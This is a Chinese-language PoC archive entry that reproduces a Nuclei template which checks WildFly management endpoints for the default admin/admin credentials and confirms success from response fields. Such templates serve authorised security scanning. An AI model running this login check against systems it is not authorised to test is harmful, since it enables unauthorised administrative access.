---
title: 'wildfly-default-login: Wildfly - Default Admin Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Wildfly
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wildfly/wildfly-default-login.yaml
biupoc_url: https://poc.biu.life/ti/C6FMo1BcfSXnJPNKCro6AxPbY_f14enkdA1P2Zd57exiadWv1giR_JUl7Utm7-AUJE6i2xYpp4TFy0__NL7C4U4
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wildfly/wildfly-default-login.yaml
- https://docs.wildfly.org/19/Admin_Guide.html
- https://docs.jboss.org/author/display/WFLY/Admin%20Guide.html
- https://www.baeldung.com/wildfly-remote-access
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://www.mastertheboss.com/jbossas/jboss-configuration/how-to-access-wildfly-admin-console/
- https://docs.wildfly.org/39/Getting_Started_Guide.html
- https://github.com/dcm4che/dcm4chee-arc-light/discussions/4332
---

# wildfly-default-login: Wildfly - Default Admin Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/C6FMo1BcfSXnJPNKCro6AxPbY_f14enkdA1P2Zd57exiadWv1giR_JUl7Utm7-AUJE6i2xYpp4TFy0__NL7C4U4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Wildfly
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Wildfly default admin login credentials were successful.

## PoC

```yaml
id: wildfly-default-login

info:
  name: Wildfly - Default Admin Login
  author: s0obi
  severity: high
  description: |
    Wildfly default admin login credentials were successful.
  reference:
    - https://docs.wildfly.org/26.1/#administrator-guides
  metadata:
    max-request: 1
  tags: wildfly,default-login,vuln

http:
  - raw:
      - |
        GET /management HTTP/1.1
        Host: {{Hostname}}

    digest-username: admin
    digest-password: admin

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "management-major-version"
          - "product-version"
        condition: and

      - type: word
        part: header
        words:
          - "application/json"

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100cf078bebba067725b475fd999c726c3dfc8cc0728fb91439e0428e9f26ed2e600220454a674e2138c53762631b54451e2239a4c3dd9efed9669d512ae55d2e5d3cf2:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wildfly-default-login-wildfly-default-admin-login.yaml`](../../pocs/2025/2025_wildfly-default-login-wildfly-default-admin-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/wildfly/wildfly-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/wildfly/wildfly-default-login.yaml
- https://docs.wildfly.org/19/Admin_Guide.html
- https://docs.jboss.org/author/display/WFLY/Admin%20Guide.html
- https://www.baeldung.com/wildfly-remote-access
- https://www.cobalt.io/vulnerability-wiki/inf1/network-weak-deafault-credentials-jboss
- https://www.mastertheboss.com/jbossas/jboss-configuration/how-to-access-wildfly-admin-console/
- https://docs.wildfly.org/39/Getting_Started_Guide.html
- https://github.com/dcm4che/dcm4chee-arc-light/discussions/4332
